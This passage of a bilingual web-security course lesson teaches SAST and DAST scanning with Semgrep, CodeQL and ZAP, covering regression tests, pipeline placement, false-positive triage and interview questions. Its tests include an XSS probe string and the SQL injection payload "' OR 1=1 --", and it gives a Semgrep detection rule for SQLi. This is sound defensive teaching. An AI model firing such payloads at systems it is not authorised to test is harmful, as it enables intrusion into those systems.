test('SCAN-01 (ZAP Passive): baseline headers and HttpOnly cookie stay enforced', async () =&gt; {
  const res = await fetch(&#96;&#36;{BASE}/&#96;);
  assert.equal(res.status, 200);
  assert.ok(res.headers.get('content-security-policy')?.includes("default-src 'self'"));
  assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(res.headers.get('x-powered-by'), null);
  assert.match(res.headers.get('set-cookie') || '', /HttpOnly/i);
});

test('SCAN-02 (ZAP Active): reflected XSS probe is HTML-escaped', async () =&gt; {
  const probe = '"&gt;&lt;zapprobe123&gt;';
  const res = await fetch(&#96;&#36;{BASE}/search?q=&#36;{encodeURIComponent(probe)}&#96;);
  const body = await res.text();
  assert.equal(body.includes(probe), false);
  assert.equal(body.includes('&amp;lt;zapprobe123&amp;gt;'), true);
});

test('SCAN-03 (CodeQL SQLi): parameterized query blocks OR 1=1 payload and private rows', async () =&gt; {
  const payload = "' OR 1=1 --";
  const res = await fetch(&#96;&#36;{BASE}/api/books?title=&#36;{encodeURIComponent(payload)}&#96;);
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(data.items.length, 0);
});

test('SCAN-04 (Triage Policy): suppression gate rejects expired or vague false-positive entries', () =&gt; {
  const today = '2026-12-01';
  const valid = {
    fingerprint: 'fp-fixture-002',
    reason: 'Isolated unit-test fixture; never bundled or executed in production.',
    reviewer: 'sec-lead',
    expiresAt: '2027-06-01',
  };
  const vague = { fingerprint: 'fp-x', reason: 'ok', reviewer: 'dev', expiresAt: '2027-06-01' };
  const expired = { ...valid, expiresAt: '2026-01-15' };

  assert.equal(validateSuppressionRecord(valid, today), true);
  assert.equal(validateSuppressionRecord(vague, today), false);
  assert.equal(validateSuppressionRecord(expired, today), false);
});</code></pre>

<p>Run <code>node --test --test-reporter=spec chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</code>:</p>
<div class="out">✔ SCAN-01 (ZAP Passive): baseline headers and HttpOnly cookie stay enforced (16.574209ms)
✔ SCAN-02 (ZAP Active): reflected XSS probe is HTML-escaped (2.565375ms)
✔ SCAN-03 (CodeQL SQLi): parameterized query blocks OR 1=1 payload and private rows (1.608917ms)
✔ SCAN-04 (Triage Policy): suppression gate rejects expired or vague false-positive entries (0.166834ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 111.668958</div>

<p>Put all four pieces onto a single pipeline map so you know <em>when</em> each scanner runs without slowing down daily coding:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">IDE &amp; Pre-commit (seconds)</div><div class="lz-nsub">Semgrep IDE extension + secret scanning (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a>) catch unsafe sinks and leaked tokens before code leaves your laptop.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Every Pull Request (1–5 minutes)</div><div class="lz-nsub">Diff-aware Semgrep (high-confidence + custom company rules), CodeQL PR analysis, and fast <code>node:test</code> regression gates upload SARIF results directly onto the PR diff.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Staging / Nightly DAST (scheduled)</div><div class="lz-nsub">ZAP Baseline Passive Scan runs on every staging deploy behind real <code>nginx</code>; authenticated ZAP Active Scan runs nightly on an isolated staging container with dummy data.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Human Security Review (high-risk PRs &amp; releases)</div><div class="lz-nsub">Humans focus on what scanners cannot understand: IDOR ownership, OAuth account-merge rules, payment state transitions, and session revocation (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming "0 alerts from ZAP + Semgrep + CodeQL" means your app is 100% secure.</strong> Automated scanners excel at known technical patterns (injection, XSS, weak crypto, missing headers), yet they suffer from <strong>false negatives</strong> on domain logic. A scanner cannot tell that <code>POST /api/bookings/1002/cancel</code> belongs to another student (IDOR), that merging an OAuth login into an unverified email account kept a stranger's password, or that <code>roleVersion</code> was incremented without any middleware checking it. Always combine automated scanners with role-matrix authorisation tests (<a href="/courses/web-security/learn?lessonSlug=sec-3-4-test-quyen">Lesson 3.4</a>) and manual codebase review (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</p></div>

<h3>7. What actually works vs. common half-fixes people think are enough</h3>
<table>
<thead>
<tr><th>Common half-fix (looks thorough, still fails)</th><th>Why it is not enough</th><th>What actually works</th></tr>
</thead>
<tbody>
<tr><td>Running ZAP on <code>http://staging/</code> without logging in</td><td>ZAP only crawls the public landing and login pages; the real API endpoints behind auth are never touched</td><td>Feed ZAP an OpenAPI/Swagger spec plus a test account token/session header so it scans authenticated routes</td></tr>
<tr><td>Silencing warnings with bare <code>// nosemgrep</code></td><td>Suppresses <em>all</em> rules on that line forever — hiding future vulnerabilities introduced in the same statement</td><td>Always specify the exact rule ID + written justification + reviewer approval, and prefer fixing or tuning the rule</td></tr>
<tr><td>Running SAST only once before final demo</td><td>New PRs re-introduce vulnerable patterns days later; legacy backlog piles up unmanageably</td><td>Run diff-aware Semgrep + CodeQL on every PR so <em>new</em> findings block merge while legacy issues are tracked separately</td></tr>
<tr><td>Using only SAST and skipping DAST completely</td><td>SAST reads source code only; it cannot see <code>nginx</code> dropping headers, bad TLS, or live runtime CORS behaviour</td><td>Pair SAST (Semgrep + CodeQL) with staging DAST (ZAP Baseline behind real <code>nginx</code>/HTTPS)</td></tr>
<tr><td>Suppressing an Accepted Risk with no expiry date</td><td>"Temporary dev route" stays open in production a year later because nobody remembers to revisit it</td><td>Track suppressions with an explicit <code>expiresAt</code> date and fail CI when a suppression expires without re-review</td></tr>
<tr><td>Relying only on generic community rule packs</td><td>Generic rules do not know your project's custom auth middleware or upload helper (<code>safePresignContentType</code>)</td><td>Write 5–10 custom Semgrep rules enforcing your own project's security wrappers and forbidden patterns</td></tr>
</tbody>
</table>

<h3>8. On the Spring Boot / Java side — and advanced variants</h3>
<p>If your internship or enterprise team builds backends with <strong>Spring Boot 3 + Java</strong> (<a href="/courses/spring-boot">Spring Boot course</a>), the exact same three-tool architecture applies — with a few JVM-specific strengths:</p>
<ul>
<li><strong>Semgrep for Java/Spring:</strong> Use official rulesets <code>p/java</code> and <code>p/spring</code>, plus custom rules catching risky patterns like concatenating strings inside <code>JdbcTemplate.query(...)</code> or widening <code>.requestMatchers("/api/**").permitAll()</code>.</li>
<li><strong>CodeQL for <code>java-kotlin</code>:</strong> Add <code>java-kotlin</code> to your GitHub Actions CodeQL matrix. CodeQL traces taint seamlessly from <code>@RequestParam</code>, <code>@PathVariable</code>, and <code>@RequestBody</code> through Spring services into JPA native queries, <code>JdbcTemplate</code>, or <code>ProcessBuilder</code>. (Alongside CodeQL, many Java teams also run <strong>SpotBugs + FindSecBugs</strong> in Maven/Gradle for bytecode-level checks.)</li>
<li><strong>OWASP ZAP:</strong> Completely language-agnostic — point ZAP at your running Spring Boot staging container (and import your <code>springdoc-openapi</code> <code>/v3/api-docs</code> JSON!) to automatically discover and probe every REST controller endpoint.</li>
</ul>

<p><em>(Illustrative Semgrep custom rule for Spring Boot — not executed in this Node.js sandbox; it mirrors our custom Node upload guardrail above. Note that <code>&#36;SQL</code> and <code>&#36;INPUT</code> are Semgrep metavariables matching any Java expression.)</em></p>
<pre><code class="language-text"><span class="tok-comment"># .semgrep/spring-security-rules.yml (illustrative YAML for Spring Boot)</span>
rules:
  - id: org.spring.jdbctemplate-string-concat-sqli
    languages: [java]
    severity: ERROR
    message: "Do not concatenate strings inside JdbcTemplate; use ? placeholders and query arguments."
    patterns:
      - pattern: &#36;JDBC.query(&#36;SQL + &#36;INPUT, ...)
    metadata:
      cwe: "CWE-89: SQL Injection"</code></pre>

<p><strong>Three advanced scanning concepts interviewers and senior AppSec engineers value:</strong></p>
<ol>
<li><strong>Authenticated &amp; API-driven DAST:</strong> Modern SPAs (React/Next.js) and REST APIs rarely expose links via plain HTML <code>&lt;a href&gt;</code> tags, so a basic web spider misses most endpoints. Passing an OpenAPI/Swagger specification and a staging auth token into ZAP's API Scan (<code>zap-api-scan.py</code>) dramatically increases endpoint coverage.</li>
<li><strong>Diff-aware (PR-scoped) scanning:</strong> When onboarding Semgrep or CodeQL onto an existing legacy codebase with dozens of older findings, blocking every PR on old debt halts development. Configure CI to fail <em>only</em> on newly introduced findings in the PR diff, while triaging legacy findings into scheduled sprint tickets.</li>
<li><strong>Custom rules &amp; IAST (Interactive Application Security Testing):</strong> Writing a handful of custom Semgrep rules for your company's own helpers (upload guards, auth decorators, internal RPC wrappers) often delivers far higher true-positive precision than turning on hundreds of generic rules. Some larger enterprises also add <strong>IAST</strong> agents instrumented inside staging JVMs/Node processes during QA tests to combine runtime visibility with line-level stack traces.</li>
</ol>

<h3>How companies do this in practice</h3>
<p>In real software teams (including large outsourcers and product companies), automated scanning follows a calm, predictable rollout rather than a noisy overnight switch:</p>
<ul>
<li><strong>Phased rollout ("Audit &rarr; Diff-block &rarr; Full-enforce"):</strong> Week 1 runs Semgrep and CodeQL in non-blocking visibility mode so the security/backend leads measure false-positive rate and tune noisy rules. Week 2 blocks PRs only on <em>new</em> high-confidence <code>ERROR</code> findings.</li>
<li><strong>Single pane of glass via SARIF:</strong> Semgrep and CodeQL upload native SARIF 2.1.0 files, while ZAP reports are converted to SARIF (via ZAP's <code>sarif-json</code> report add-on / Automation Framework or a converter) before uploading to GitHub Security (or a central triage platform like DefectDojo), so engineers review every finding in one workflow with consistent fingerprints.</li>
<li><strong>Clear SLA &amp; ownership:</strong> High/Critical True Positives block release immediately; Medium findings get sprint tickets; every false-positive suppression requires a peer reviewer and an expiration date so "temporary" exceptions never become permanent holes (<a href="/courses/devsecops">DevSecOps course</a>).</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"What is the difference between SAST (Semgrep, CodeQL) and DAST (OWASP ZAP), and why do teams use both?"</strong><br>
<em>Strong answer:</em> SAST analyses source code without running the app — Semgrep matches AST structural patterns quickly on every PR (great for fast feedback and custom company rules), while CodeQL builds a semantic database to trace multi-file taint flows from source to sink. DAST (ZAP) probes the running app over HTTP like an external attacker, catching deployment/runtime issues SAST cannot see (<code>nginx</code> headers, cookie flags, live CORS, unescaped responses). Neither replaces the other, and neither catches complex business-logic flaws like IDOR without auth tests and manual review.</li>
<li><strong>"You enable a security scanner in CI and it immediately reports 80 warnings, half of which look like false positives. How do you handle it?"</strong><br>
<em>Strong answer:</em> Never tell developers to ignore CI or slap bare <code>// nosemgrep</code> everywhere. First, switch noisy/audit rules to non-blocking mode and gate PRs only on <em>new</em> high-confidence findings (diff-aware scanning). Second, triage existing findings using SARIF fingerprints: fix real bugs and add regression tests, tune rules (e.g., excluding test fixtures or registering our custom sanitiser), and require every remaining false-positive suppression to name the exact rule ID, written justification, reviewer, and expiration date.</li>
<li><strong>"Why shouldn't you run ZAP's Full Active Scan against your production website?"</strong><br>
<em>Strong answer:</em> Active Scan sends hundreds or thousands of attack payloads (SQLi, XSS, path traversal, form submissions) across discovered routes. On production, that can mutate or corrupt live user data, trigger real emails/webhooks/orders, trip rate limiters or cause a self-inflicted DoS, and pollute production monitoring. Run Active Scan only against an isolated local or staging environment with dummy data, and use Passive / read-only checks cautiously where authorised.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four local scripts in order and verify every output: <code>node chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code>, <code>node chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</code>, <code>node chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</code>.</li>
<li>Make a local copy of <code>chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code> and add one new Passive Scan check for missing <code>X-Frame-Options</code> (<code>CWE-1021</code>, Risk: <code>Medium</code>). Confirm the vulnerable server climbs to <code>8 alerts</code> while the hardened server stays at <code>0 alerts</code>.</li>
<li>Make a local copy of <code>chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>, resolve the three actionable findings (remove them from <code>SARIF_REPORT</code> to simulate patching them) and renew the expired <code>fp-dev-csp-006</code> baseline entry to <code>2027-06-01</code>. Re-run and verify the verdict flips to <code>CI Gate Verdict: PASS</code>.</li>
<li>Optional (if Docker / Semgrep are installed on your machine): start OWASP Juice Shop (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a>) locally on <code>127.0.0.1:3000</code>, run the real <code>zap-baseline.py</code> Docker command from Section 3 against it, check <code>echo &#36;?</code> (expect exit code <code>2</code> for <code>WARN</code>), inspect the HTML report and classify 3 alerts as TP or FP; then try <code>semgrep scan --config p/javascript --error</code> on a small local folder to observe exit code <code>1</code> on blocking findings.</li>
</ol>
<p><strong>Done when:</strong> Your modified Demo 1 prints <code>Summary: 8 alerts</code> on the vulnerable server and <code>Alerts: 0</code> on the hardened server; your modified Demo 3 prints <code>CI Gate Verdict: PASS (blocking errors=0, expired suppressions=0)</code>; and Demo 4 passes <code>4/4</code> regression tests.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SAST (Static Application Security Testing)</span><span class="v">Analysing source code or bytecode without running the app (e.g., Semgrep, CodeQL) to spot dangerous patterns and taint flows early.</span></div>
<div class="kv"><span class="k">DAST (Dynamic Application Security Testing)</span><span class="v">Testing a live running web application over HTTP from the outside (e.g., ZAP) to catch runtime, proxy, header, and live injection bugs.</span></div>
<div class="kv"><span class="k">AST (Abstract Syntax Tree)</span><span class="v">The structured tree representation of code grammar that lets Semgrep ignore comments and understand variables instead of matching raw text.</span></div>
<div class="kv"><span class="k">Taint tracking (Source &rarr; Barrier &rarr; Sink)</span><span class="v">Tracing untrusted input from an entry point (source) across functions to a dangerous API (sink), clearing taint if a valid sanitiser (barrier) intervenes.</span></div>
<div class="kv"><span class="k">SARIF 2.1.0</span><span class="v">Static Analysis Results Interchange Format — the standard JSON format emitted natively by CodeQL and Semgrep (and by ZAP via its <code>sarif-json</code> report add-on or a converter) and consumed by GitHub Code Scanning.</span></div>
<div class="kv"><span class="k">False Positive (FP)</span><span class="v">A scanner alert raised on safe code; must be triaged and suppressed narrowly with rule ID, reason, reviewer, and expiry — never blindly ignored.</span></div>
<div class="kv"><span class="k">False Negative (FN)</span><span class="v">A real vulnerability that a scanner fails to detect (especially business-logic and IDOR flaws) — the reason manual review and auth tests remain essential.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Pair three complementary scanners: <strong>Semgrep</strong> for fast AST pattern &amp; custom org rules on PRs, <strong>CodeQL</strong> for deep cross-file taint tracking, and <strong>ZAP</strong> for runtime HTTP Passive/Active scanning behind real proxies.</li>
<li>Know the difference between ZAP <strong>Passive Scan</strong> (read-only observation, safe for staging CI) and <strong>Active Scan</strong> (injects real attack probes — strictly for isolated local/staging test apps, never production or third-party sites).</li>
<li>Naive regex fails on comments, constants, and multi-hop data flows; AST rules eliminate text noise, and taint tracking traces <code>Source &rarr; Step &rarr; Barrier &rarr; Sink</code> across functions.</li>
<li>Standardise scanner output in <strong>SARIF 2.1.0</strong> and triage systematically: fix True Positives with permanent <code>node:test</code> regression gates, and suppress verified False Positives narrowly with rule ID, justification, reviewer, and an expiration date.</li>
<li>Avoid alert fatigue by starting with high-confidence, diff-aware PR checks rather than blocking builds on hundreds of noisy legacy warnings on day one.</li>
<li>Never equate "0 scanner alerts" with "100% secure" — scanners miss business-logic flaws, which is exactly why <a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a> teaches systematic manual codebase review next.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 10.3 — Reviewing a real codebase</span><span class="lc-sub">Learn how to trace data flows by hand and catch the business-logic and trust-boundary bugs that automated scanners miss.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Related course: DevSecOps — Security in CI/CD</span><span class="lc-sub">Integrate SAST, DAST, SARIF triage, and policy-as-code gates smoothly into automated delivery pipelines.</span></span>
</a>
<a class="link-card" href="/courses/github-actions">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Related course: GitHub Actions</span><span class="lc-sub">Build, schedule, and harden workflows including CodeQL, Semgrep, and SARIF uploads to the GitHub Security tab.</span></span>
</a>
<a class="link-card" href="https://www.zaproxy.org/docs/docker/baseline-scan/" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">ZAP Official Docs — Docker Baseline Scan</span><span class="lc-sub">Official flags, exit codes, and configuration options for running ZAP's passive baseline scan in Docker and CI.</span></span>
</a>
<a class="link-card" href="https://semgrep.dev/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Semgrep Official Documentation</span><span class="lc-sub">Reference for running Semgrep CLI, writing custom YAML pattern and taint rules, and managing rule suppressions cleanly.</span></span>
</a>
<a class="link-card" href="https://codeql.github.com/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🧬</span>
  <span class="lc-body"><span class="lc-title">CodeQL Official Documentation</span><span class="lc-sub">Learn how CodeQL models sources, sinks, and data-flow queries for JavaScript/TypeScript and Java/Kotlin repositories.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official Standard</span><span class="lc-sub">Map scanner findings (CWEs from ZAP, Semgrep, and CodeQL) cleanly to the current OWASP Top 10:2025 risk categories.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 10 · Bài 10.2 · Rà soát bảo mật cho dự án của bạn</span>
<h2>Công cụ quét tự động bắt được lỗi mà mắt thường bỏ sót — nếu bạn biết chạy đúng cách, đọc kết quả và lọc dương tính giả</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1</a>, bạn đã tự dựng bộ checklist thực thi được bằng <code>git grep</code>, <code>curl</code> và các script Node.js nhỏ. Biểu thức chính quy (regex) rất nhanh cho những lỗi lộ thiên, nhưng sẽ bó tay ngay khi dữ liệu bẩn đi vòng qua hai hàm phụ trợ, hoặc khi reverse proxy <code>nginx</code> âm thầm làm rơi mất một header bảo mật lúc chạy thật. Trong bài này, bạn sẽ nắm rõ cách ba công cụ quét chuẩn ngành bổ trợ cho nhau — <strong>Semgrep</strong> (quét tĩnh theo mẫu cấu trúc AST), <strong>CodeQL</strong> (quét tĩnh theo luồng dữ liệu ngữ nghĩa), và <strong>ZAP</strong> (quét động hộp đen qua HTTP) — tự tay chạy bốn demo bằng Node.js thuần mô phỏng đúng cơ chế hoạt động của chúng, đọc báo cáo chuẩn <strong>SARIF 2.1.0</strong>, và xử lý <strong>dương tính giả</strong> (<em>false positive</em>) mà không tự tạo điểm mù nguy hiểm.</p>

<h3>1. Ba thanh tra cho cùng một toà nhà: ZAP, Semgrep và CodeQL khác nhau ở đâu?</h3>
<p>Trước khi gõ bất kỳ lệnh Docker hay tệp cấu hình YAML nào, hãy liên tưởng tới việc kiểm định một <strong>toà chung cư vừa xây xong</strong> trước ngày bàn giao. Một thanh tra đơn lẻ không thể phát hiện hết mọi loại lỗi, nên đội kỹ thuật thuê ba chuyên gia với ba bộ đồ nghề hoàn toàn khác nhau:</p>
<ul>
<li><strong>Semgrep (SAST theo mẫu cấu trúc — <em>Static Application Security Testing</em>, kiểm thử bảo mật tĩnh):</strong> Là thanh tra cầm thước soi thẳng trên bản vẽ kiến trúc. Semgrep phân tích mã nguồn thành <strong>AST (Abstract Syntax Tree — cây cú pháp trừu tượng)</strong> — hiểu đâu là biến, đâu là lời gọi hàm, đâu là dòng chú thích thay vì coi code như văn bản thô — rồi khớp mẫu lỗi chỉ trong vài giây. Điểm mạnh nhất của Semgrep là phản hồi cực nhanh trên từng Pull Request và ép các <em>luật nội bộ của đội</em> (ví dụ: <em>"mọi chỗ gọi upload phải đi qua hàm kiểm kiểu tệp an toàn"</em>).</li>
<li><strong>CodeQL (SAST theo luồng dữ liệu ngữ nghĩa — <em>Data-Flow / Taint Tracking</em>):</strong> Là kỹ sư cấp thoát nước chuyển toàn bộ kho mã nguồn thành một cơ sở dữ liệu truy vấn được và lần theo đường ống nước xuyên qua <strong>nhiều hàm, nhiều tệp</strong>. Nó bám sát dữ liệu chưa đáng tin từ <strong>nguồn (source)</strong> (như <code>req.query.keyword</code>), kiểm xem có đi qua <strong>bộ lọc / rào chắn (sanitiser / barrier)</strong> (như <code>Number.parseInt</code> hay truy vấn tham số hoá) hay không, rồi báo động nếu dữ liệu bẩn chảy tới <strong>điểm rơi nguy hiểm (sink)</strong> (như câu SQL nối chuỗi hay lệnh shell).</li>
<li><strong>ZAP (DAST — <em>Dynamic Application Security Testing</em>, kiểm thử bảo mật động):</strong> Khởi nguồn dưới mái nhà OWASP từ năm 2010 và hiện do cộng đồng ZAP duy trì tại <code>zaproxy.org</code> (vẫn rất quen thuộc với tên gọi OWASP ZAP). ZAP là thanh tra đứng <em>bên ngoài</em> toà nhà đã đóng điện, đi xoay từng ổ khoá, đẩy từng cánh cửa và kiểm biển thoát hiểm. Nó không đọc một dòng mã nguồn nào — nó gửi request HTTP thật tới ứng dụng đang chạy (qua cả <code>nginx</code>, middleware, cookie, phản hồi từ CSDL) nên bắt được các lỗi lúc chạy thật mà công cụ đọc code tĩnh không bao giờ thấy.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-10-2-cong-cu-a1.webp" alt="Ba kỹ sư kiểm tra cùng một toà nhà từ ba góc nhìn: soi mẫu bản vẽ (Semgrep), lần theo đường ống nước qua nhiều tầng và bộ lọc (CodeQL), và thử khoá cửa từ bên ngoài (ZAP)"></p>
<p><em>Bên trái:</em> Semgrep soi mẫu cấu trúc trực tiếp trên mã nguồn. <em>Ở giữa:</em> CodeQL lần theo đường đi dữ liệu qua nhiều tệp và kiểm xem có bộ lọc chặn vết bẩn trước điểm rơi nguy hiểm hay không. <em>Bên phải:</em> ZAP thăm dò bề mặt HTTP đang chạy từ bên ngoài, bắt lỗi header, cookie, CORS, XSS và SQLi trên toàn bộ hệ thống đã triển khai.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Semgrep · SAST mẫu cấu trúc AST</span><span class="lz-v">Đọc mã nguồn (không cần build hay chạy server). Chạy trong vài giây trên mỗi PR. Rất mạnh để bắt bẫy framework, API cấm và luật riêng của đội.</span></div>
<div class="lz-layer"><span class="lz-k">CodeQL · SAST luồng dữ liệu sâu</span><span class="lz-v">Trích xuất mã thành cơ sở dữ liệu ngữ nghĩa để truy vấn luồng dữ liệu xuyên nhiều tệp. Chạy vài phút trên GitHub Actions. Bắt được injection và SSRF đi đường vòng.</span></div>
<div class="lz-layer"><span class="lz-k">ZAP · DAST quét động qua HTTP</span><span class="lz-v">Thử ứng dụng đang chạy thật qua HTTP/HTTPS (Quét thụ động + Quét chủ động). Bắt thiếu header, thiếu cờ cookie, CORS phản chiếu Origin, XSS phản xạ và SQLi thật sau proxy.</span></div>
</div>

<table>
<thead>
<tr><th>Tiêu chí</th><th>Semgrep (SAST)</th><th>CodeQL (SAST)</th><th>ZAP (DAST)</th></tr>
</thead>
<tbody>
<tr><td><strong>Thứ nó kiểm tra</strong></td><td>Mã nguồn (chế độ khớp mẫu AST + <code>mode: taint</code> trong 1 tệp ở bản OSS; xuyên tệp ở bản Pro)</td><td>Cơ sở dữ liệu ngữ nghĩa của toàn bộ kho mã nguồn</td><td>Ứng dụng web / API đang chạy thật qua HTTP(S)</td></tr>
<tr><td><strong>Cần chạy server?</strong></td><td>Không</td><td>Không (ngôn ngữ biên dịch như Java cần build hoặc <code>build-mode: none</code>)</td><td>Có (Docker cục bộ hoặc môi trường staging)</td></tr>
<tr><td><strong>Tốc độ điển hình</strong></td><td>Vài giây (lý tưởng cho từng PR / IDE)</td><td>Vài phút (PR và lịch quét định kỳ)</td><td>Quét thụ động baseline: ~1–2 phút; Quét chủ động đầy đủ: 10–60+ phút</td></tr>
<tr><td><strong>Điểm mạnh nhất</strong></td><td>Nhanh, dễ viết luật riêng cho công ty, chặn hàm nguy hiểm</td><td>Luồng source &rarr; sink xuyên nhiều tệp (SQLi, XSS, path traversal, SSRF)</td><td>Header thật, cờ cookie, CORS, lỗi cấu hình <code>nginx</code>, XSS/SQLi thực tế</td></tr>
<tr><td><strong>Điểm mù lớn nhất</strong></td><td>Luồng phức tạp xuyên nhiều tệp (bản OSS), lỗi cấu hình lúc chạy</td><td>Cấu hình hạ tầng/header lúc chạy, lỗi logic nghiệp vụ, luật phân quyền riêng</td><td>Route cần đăng nhập nếu chưa cấp token, mã chưa chạy tới, logic nghiệp vụ</td></tr>
<tr><td><strong>Ánh xạ OWASP Top 10:2025</strong></td><td>A05 Injection, A04 Crypto, A02 Cấu hình sai, chốt A01 tuỳ biến</td><td>A05 Injection, A01 SSRF/Path Traversal, A04 Crypto</td><td>A02 Security Misconfiguration, A05 Injection/XSS, A07 Cookie phiên</td></tr>
</tbody>
</table>

<p>Hãy đặt ba tình huống <strong>"nếu… thì sao"</strong> rất hay gặp khi làm đồ án SWP391, chạy VPS cá nhân, hoặc đi thực tập OJT:</p>
<ul>
<li><strong>Nếu ngay ngày đầu bạn bật toàn bộ bộ luật Semgrep và CodeQL ở chế độ chặn merge (blocking) thì sao?</strong> Hàng trăm cảnh báo mức thấp đổ ập vào mọi Pull Request. Chỉ sau một tuần, cả nhóm rơi vào tình trạng <strong>mệt mỏi cảnh báo (alert fatigue)</strong>, bắt đầu dán <code>// nosemgrep</code> bừa bãi cho qua build hoặc xin trưởng nhóm tắt luôn công cụ quét.</li>
<li><strong>Nếu bạn chạy chế độ Quét chủ động (Active Scan) của ZAP thẳng lên trang production đang có người dùng thật thì sao?</strong> Active Scan bắn hàng nghìn payload tấn công vào mọi form và tham số — nó có thể ghi dữ liệu rác vào CSDL thật, kích hoạt hàng trăm email đặt lại mật khẩu hay đơn hàng giả, bị tường lửa chặn IP, và làm sập dịch vụ người dùng thật.</li>
<li><strong>Nếu cả Semgrep, CodeQL và ZAP đều báo <code>0 alerts</code> (0 cảnh báo) thì sao?</strong> Liệu app đã an toàn tuyệt đối chưa? <strong>Chưa.</strong> Công cụ nào cũng có <strong>âm tính giả (false negative)</strong>: máy không hiểu luật nghiệp vụ của sản phẩm (ví dụ sinh viên A không được huỷ lịch đặt phòng của sinh viên B).</li>
</ul>

<div class="note-ct"><strong>Đối chiếu với sự cố thật của một dự án sinh viên đang chạy production — công cụ quét bắt được gì và bỏ sót gì?</strong> Nhìn lại các lỗi đã ghi nhận từ một dự án web sinh viên thật cho thấy ranh giới giữa máy và người cực kỳ rõ ràng. <strong>Những lỗi công cụ quét BẮT ĐƯỢC — <em>nếu bạn viết luật riêng</em>:</strong> Bộ luật SAST mặc định hiếm khi bắt phép so sánh token không hằng thời gian, và công cụ quét bí mật mặc định cũng thường không nhận ra một khoá API Giphy đặt tên chung chung. Tuy nhiên, cả ba lỗi sau đều bị bắt gọn nếu đội viết thêm <em>luật Semgrep tuỳ biến</em> cho dự án: (1) bắt buộc mọi phép so token nội bộ (như <code>X-Internal-Token</code> ở tuyến <code>/role</code>) phải đi qua <code>timingSafeEqual</code> thay vì <code>===</code>; (2) cấm đưa biến môi trường kiểu <code>NEXT_PUBLIC_*KEY</code> / <code>NEXT_PUBLIC_*SECRET</code> (như <code>NEXT_PUBLIC_GIPHY_API_KEY</code>) vào mã đóng gói phía trình duyệt; và (3) bắt buộc mọi lệnh <code>PutObjectCommand</code> / tạo URL ký sẵn (presigned URL) phải bọc <code>ContentType</code> do client gửi qua <code>safePresignContentType()</code> / <code>assertSafeUploadType</code> — luật riêng này sẽ bắt gọn cả hai tuyến thiếu kiểm tra dù trong mã có comment ghi nhầm là đã chặn mọi đường upload. <strong>Những lỗi công cụ quét BỎ SÓT (cần rà mã thủ công ở Bài 10.3 và test phân quyền ở Bài 3.4):</strong> (1) lỗi chiếm tài khoản trước khi đăng nhập OAuth (pre-account hijacking) khi gộp OAuth vào tài khoản chưa xác thực email mà giữ nguyên mật khẩu cũ; (2) đổi mật khẩu đã tăng <code>roleVersion</code> nhưng các tuyến REST và làm mới token quên không đọc <code>roleVersion</code>; và (3) Socket.IO gửi trạng thái offline cho người vừa bị chặn vì danh sách người nhận được lưu đệm (cache) từ lúc mới kết nối.</div>

<h3>2. Góc kẻ xấu: ba sự cố thật cho thấy sức mạnh và giới hạn của công cụ quét</h3>
<p>Công cụ quét không phải lý thuyết cho đẹp báo cáo; ba sự cố bảo mật lớn có nguồn rõ ràng cho thấy cả giá trị lẫn giới hạn khi gặp zero-day hoặc cấu hình sai phạm vi quét:</p>
<ul>
